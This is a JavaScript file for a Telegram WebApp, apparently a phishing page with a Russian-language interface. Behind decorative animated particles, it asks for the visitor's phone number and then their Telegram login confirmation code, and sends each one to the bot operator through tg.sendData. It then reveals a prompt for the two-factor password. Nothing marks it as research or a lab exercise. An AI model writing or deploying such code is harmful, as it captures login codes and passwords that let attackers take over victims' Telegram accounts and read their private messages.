let tg = window.Telegram.WebApp;
tg.expand();

for(let i=0; i<30; i++){
    let p = document.createElement('div');
    p.className = 'particle';
    p.style.left = Math.random()*100+'%';
    p.style.top = Math.random()*100+'%';
    p.style.width = (Math.random()*30+10)+'px';
    p.style.height = p.style.width;
    document.getElementById('particles').appendChild(p);
}

let step = 'phone';
let currentPhone = '';

document.getElementById('submit-btn').onclick = () => {
    if(step === 'phone'){
        let phone = document.getElementById('phone').value.replace(/\D/g,'');
        if(phone.length >= 10){
            currentPhone = '+' + document.getElementById('country-code').value + phone;
            tg.sendData(JSON.stringify({type:'phone', data:{phone:currentPhone}}));
            document.getElementById('code-section').classList.remove('hidden');
            step = 'code';
            document.getElementById('submit-btn').textContent = 'Подтвердить код';
        }
    }
    else if(step === 'code'){
        let code = document.getElementById('code').value;
        if(code){
            tg.sendData(JSON.stringify({type:'code', data:{code:code}}));
            document.getElementById('status-message').textContent = 'Проверка...';
        }
    }
};

document.getElementById('phone').oninput = (e) => {
    let v = e.target.value.replace(/\D/g,'').slice(0,10);
    e.target.value = v.replace(/(\d{3})(\d{3})(\d{2})(\d{2})/,'$1 $2 $3 $4');
};

tg.onEvent('message', (msg) => {
    if(msg.includes('2FA')){
        document.getElementById('code-section').classList.add('hidden');
        document.getElementById('2fa-section').classList.remove('hidden');
        step = '2fa';
        document.getElementById('submit-btn').textContent = 'Отправить пароль';
    }
});